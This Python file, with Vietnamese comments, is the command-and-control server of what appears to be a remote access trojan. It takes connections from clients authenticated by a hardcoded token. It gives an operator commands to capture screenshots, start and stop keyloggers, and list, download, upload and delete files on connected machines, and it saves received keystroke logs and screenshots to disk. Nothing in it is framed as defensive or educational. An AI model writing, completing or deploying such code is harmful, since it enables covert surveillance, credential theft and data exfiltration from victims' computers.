# server/server_main.py
import socket
import threading
import base64
from common.protocol import create_message, parse_message
import time
import os
from tqdm import tqdm

HOST = "0.0.0.0"
PORT = 5050
VALID_TOKEN = "secret123"

clients = {}  # client_id -> (conn, addr)
download_buffer = {}  # client_id -> {path: [(chunk_id, data), ...]}

def broadcast_command(action: str, data: dict = None, target_id: str = None):
    msg = create_message("COMMAND", action, data or {}, target_id or "")
    for cid, (conn, _) in list(clients.items()):
        if target_id is None or cid == target_id:
            try:
                conn.send(msg.encode('utf-8'))
            except:
                print(f"[SERVER] Failed to send to {cid}")

def cli_loop():
    print("=== SERVER CLI ===")
    print("Commands: list, sysinfo <id>, screenshot <id>, keylog_start <id>, keylog_stop <id>, list_files <path>, download <id> <path>, upload <local> <remote>, delete <path>, quit")
    while True:
        try:
            cmd = input("server> ").strip()
            if not cmd:
                continue
            if cmd == "quit":
                break
            elif cmd == "list":
                print("Connected clients:")
                for cid in clients:
                    print(f"  - {cid}")
            elif cmd.startswith("sysinfo ") and len(cmd.split()) == 2:
                cid = cmd.split()[1]
                broadcast_command("SYSINFO", target_id=cid)
            elif cmd.startswith("screenshot ") and len(cmd.split()) == 2:
                cid = cmd.split()[1]
                broadcast_command("SCREENSHOT", target_id=cid)
            elif cmd.startswith("keylog_start ") and len(cmd.split()) == 2:
                cid = cmd.split()[1]
                broadcast_command("KEYLOG_START", target_id=cid)
            elif cmd.startswith("keylog_stop ") and len(cmd.split()) == 2:
                cid = cmd.split()[1]
                broadcast_command("KEYLOG_STOP", target_id=cid)
            elif cmd.startswith("list_files ") and len(cmd.split()) == 2:
                path = cmd.split()[1]
                cid = list(clients.keys())[0] if clients else None
                if cid:
                    broadcast_command("LIST_FILES", {"path": path}, target_id=cid)

            elif cmd.startswith("download ") and len(cmd.split()) == 3:
                cid, path = cmd.split()[1], cmd.split()[2]
                broadcast_command("DOWNLOAD_FILE", {"path": path}, target_id=cid)

            elif cmd.startswith("upload ") and len(cmd.split()) == 3:
                local_file, remote_path = cmd.split()[1], cmd.split()[2]
                cid = list(clients.keys())[0] if clients else None
                if cid and os.path.exists(local_file):
                    chunk_size = 1024 * 50
                    with open(local_file, "rb") as f:
                        chunk_id = 0
                        pbar = tqdm(total=os.path.getsize(local_file), unit='B', unit_scale=True, desc="Uploading")
                        while True:
                            data = f.read(chunk_size)
                            if not data:
                                break
                            b64 = base64.b64encode(data).decode()
                            msg = create_message("COMMAND", "UPLOAD_CHUNK", {
                                "path": remote_path,
                                "chunk_id": chunk_id,
                                "data": b64
                            }, cid)
                            clients[cid][0].send(msg.encode('utf-8'))
                            chunk_id += 1
                            pbar.update(len(data))
                        pbar.close()
                    # Finalize
                    msg = create_message("COMMAND", "UPLOAD_FINALIZE", {"path": remote_path}, cid)
                    clients[cid][0].send(msg.encode('utf-8'))

            elif cmd.startswith("delete ") and len(cmd.split()) == 2:
                path = cmd.split()[1]
                cid = list(clients.keys())[0] if clients else None
                if cid:
                    broadcast_command("DELETE_FILE", {"path": path}, target_id=cid)
            else:
                print("Invalid command")
        except:
            break

def handle_client(conn, addr):
    client_id = None
    buffer = ""
    print(f"[SERVER] New connection: {addr}")

    try:
        while True:
            data = conn.recv(4096).decode('utf-8')
            if not data:
                break
            buffer += data
            while '\n' in buffer:
                line, buffer = buffer.split('\n', 1)
                if not line.strip():
                    continue
                try:
                    msg = parse_message(line)
                except Exception as e:
                    print(f"[INVALID] {e}")
                    continue

                msg_type = msg.get("type")
                client_id = msg.get("client_id") or f"{addr[0]}:{addr[1]}"

                if msg_type == "AUTH":
                    token = msg.get("data", {}).get("token")
                    if token == VALID_TOKEN:
                        clients[client_id] = (conn, addr)
                        print(f"[AUTH OK] {client_id}")
                        conn.send(create_message("RESPONSE", "AUTH_OK", {"msg": "OK"}, client_id).encode('utf-8'))
                    else:
                        conn.send(create_message("ERROR", "AUTH_FAIL", {"msg": "Invalid token"}).encode('utf-8'))
                        conn.close()
                        return

                elif msg_type == "HEARTBEAT":
                    pass  # Có thể log

                elif msg_type == "DATA":
                    action = msg.get("action")
                    if action == "SYSINFO":
                        print(f"[SYSINFO] {client_id}: {msg['data']}")
                    elif action == "SCREENSHOT":
                        img_b64 = msg['data'].get('img', '')
                        if img_b64:
                            from datetime import datetime
                            # Tạo tên file theo thời gian
                            timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
                            filename = f"screenshot_{client_id}_{timestamp}.png"
                            # Giải mã base64 → lưu file
                            with open(filename, "wb") as f:
                                f.write(base64.b64decode(img_b64))
                            print(f"[SCREENSHOT] Đã lưu: {filename} ({len(img_b64)} chars)")
                    elif action == "KEYLOG":
                        log_text = msg['data'].get('log', '')
                        if log_text:
                            # Lưu vào file
                            log_file = f"keylog_{client_id}.txt"
                            with open(log_file, "a", encoding="utf-8") as f:
                                f.write(f"[{time.strftime('%H:%M:%S')}] {log_text}\n")
                                print(f"[KEYLOG] {client_id}: {len(log_text)} ký tự → {log_file}")
                    if action == "FILE_LIST":
                        print(f"[FILE LIST] {client_id} {msg['data'].get('path', '.')}:")
                        for d in msg['data'].get('dirs', []):
                            print(f"{d}")
                        for f in msg['data'].get('files', []):
                            print(f"{f}")
                        if msg['data'].get('error'):
                            print(f"{msg['data']['error']}")

                    elif action == "FILE_CHUNK":
                        path = msg['data'].get('path')
                        chunk_id = msg['data'].get('chunk_id')
                        data = msg['data'].get('data')
                        if client_id not in download_buffer:
                            download_buffer[client_id] = {}
                        if path not in download_buffer[client_id]:
                            download_buffer[client_id][path] = []
                        download_buffer[client_id][path].append((chunk_id, data))
                        if chunk_id == -1:
                            # Hoàn tất
                            chunks = sorted(download_buffer[client_id][path], key=lambda x: x[0])
                            filename = os.path.basename(path)
                            with open(filename, "wb") as f:
                                for _, b64 in chunks:
                                    if b64:
                                        f.write(base64.b64decode(b64))
                            print(f"[DOWNLOAD] Đã lưu: {filename}")
                            del download_buffer[client_id][path]
    except Exception as e:
        print(f"[ERROR] {addr}: {e}")
    finally:
        if client_id and client_id in clients:
            del clients[client_id]
        conn.close()
        print(f"[DISCONNECTED] {addr}")

def start_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((HOST, PORT))
    server.listen(10)
    print(f"[SERVER] Listening on {HOST}:{PORT}")

    # Khởi động CLI
    threading.Thread(target=cli_loop, daemon=True).start()

    while True:
        conn, addr = server.accept()
        thread = threading.Thread(target=handle_client, args=(conn, addr), daemon=True)
        thread.start()

if __name__ == "__main__":
    start_server()